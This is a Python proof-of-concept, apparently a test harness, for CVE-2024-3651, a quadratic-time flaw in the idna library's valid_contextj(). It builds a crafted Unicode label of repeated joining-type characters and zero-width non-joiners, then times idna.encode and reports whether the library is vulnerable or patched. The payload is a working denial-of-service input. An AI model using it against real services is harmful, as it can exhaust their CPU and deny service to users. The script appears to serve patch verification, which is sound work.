"""
PoC for CVE-2024-3651 — idna ReDoS / quadratic complexity in valid_contextj().

valid_contextj() (idna/core.py) scans backward and forward when it encounters a
ZWNJ (U+200C) codepoint. In idna ≤ 3.6, both loops lack an `else: break` clause
for joining_type values that are neither T, L/D, nor R/D (e.g. U=ZWNJ itself).
This means the loops continue scanning past such characters instead of stopping,
turning O(N) label processing into O(N²) total work.

Exploitable pattern: L [T ZWNJ]^M T D
  - L = PVALID L-type (backward scan terminates successfully)
  - T = PVALID T-type (causes `continue` in loop — scan keeps going)
  - ZWNJ = CONTEXTJ (joining_type U — falls through in v3.6, breaks in v3.7 fix)
  - D = PVALID D-type at end (forward scan terminates successfully)

With M=3000, idna 3.6 takes ~3 seconds. With the fix (v3.7), it takes <1ms.
"""

import json
import signal
import sys
import time

sys.path.insert(0, "/workspace")
import idna  # noqa: E402

L = "ꡲ"   # PVALID, L-type joining
T = "ᢅ"   # PVALID, T-type joining (Mongolian FVS1)
D = "ؠ"   # PVALID, D-type joining (Arabic letter)
ZWNJ = "‌"

M = 3000
payload = L + (T + ZWNJ) * M + T + D

TIMEOUT_S = 2


def _alarm_handler(signum, frame):
    raise TimeoutError("timed out — quadratic scan still running")


signal.signal(signal.SIGALRM, _alarm_handler)
signal.alarm(TIMEOUT_S)

t0 = time.perf_counter()
outcome = "vulnerable"
try:
    idna.encode(payload + ".com")
    outcome = "blocked"
except TimeoutError:
    outcome = "vulnerable"
except Exception:
    # Any idna error other than timeout means processing completed quickly.
    outcome = "blocked"
finally:
    signal.alarm(0)

elapsed = time.perf_counter() - t0

print(json.dumps({
    "schema_version": "1.0",
    "harness_ok": True,
    "outcome": outcome,
    "elapsed_ms": round(elapsed * 1000, 1),
    "payload_len": len(payload),
}))
